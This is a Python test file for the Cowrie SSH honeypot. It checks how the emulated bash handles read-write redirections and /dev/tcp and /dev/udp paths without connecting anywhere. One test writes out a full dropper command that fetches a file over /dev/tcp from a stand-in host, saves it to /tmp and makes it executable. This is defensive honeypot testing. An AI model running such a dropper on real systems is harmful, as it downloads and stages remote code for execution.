# SPDX-FileCopyrightText: 2026 Thomas Frey
#
# SPDX-License-Identifier: BSD-3-Clause

# ABOUTME: "<>" and "<&" redirections, and /dev/tcp and /dev/udp paths, as
# ABOUTME: bash 5.3 handles them, without the honeypot connecting anywhere.

from __future__ import annotations

from cowrie.test.shell_session import ShellSessionTestCase


class ReadWriteRedirectTests(ShellSessionTestCase):
    def test_dev_tcp_is_refused_and_the_list_stops(self) -> None:
        self.assertEqual(
            self._run("bash -c 'exec 6<>/dev/tcp/192.0.2.1/80 && echo a; echo rc=$?'"),
            b"bash: connect: Connection refused\n"
            b"bash: line 1: /dev/tcp/192.0.2.1/80: Connection refused\n"
            b"rc=1\n",
        )

    def test_a_dropper_that_reads_from_dev_tcp_stops_at_the_connection(self) -> None:
        self.assertEqual(
            self._run(
                "bash -c \"exec 6<>/dev/tcp/192.0.2.1/8000 && echo -n 'GET /x' >&6"
                ' && cat 0<&6 > /tmp/x && chmod +x /tmp/x"; echo rc=$?; ls /tmp/x'
            ),
            b"bash: connect: Connection refused\n"
            b"bash: line 1: /dev/tcp/192.0.2.1/8000: Connection refused\n"
            b"rc=1\n"
            b"ls: cannot access '/tmp/x': No such file or directory\n",
        )

    def test_dev_udp_opens(self) -> None:
        self.assertEqual(
            self._run("exec 3<>/dev/udp/192.0.2.1/9; echo x >&3; echo rc=$?"),
            b"rc=0\n",
        )

    def test_a_file_opened_read_write_is_created_and_kept(self) -> None:
        self.assertEqual(
            self._run(
                "echo hi 3<>/tmp/rw; ls /tmp/rw; echo data > /tmp/f; cat <>/tmp/f"
            ),
            b"hi\n/tmp/rw\ndata\n",
        )

    def test_input_duplication(self) -> None:
        self.assertEqual(
            self._run("echo x > /tmp/f1; exec 5</tmp/f1; cat 0<&5; cat <&-; echo $?"),
            b"x\n0\n",
        )

    def test_input_duplication_of_a_read_write_descriptor(self) -> None:
        self.assertEqual(
            self._run("echo x > /tmp/f2; exec 5<>/tmp/f2; cat <&5; echo rc=$?"),
            b"x\nrc=0\n",
        )

    def test_input_duplication_of_a_word_is_ambiguous(self) -> None:
        self.assertEqual(
            self._run("cat <&f1; echo rc=$?"),
            b"-bash: f1: ambiguous redirect\nrc=1\n",
        )
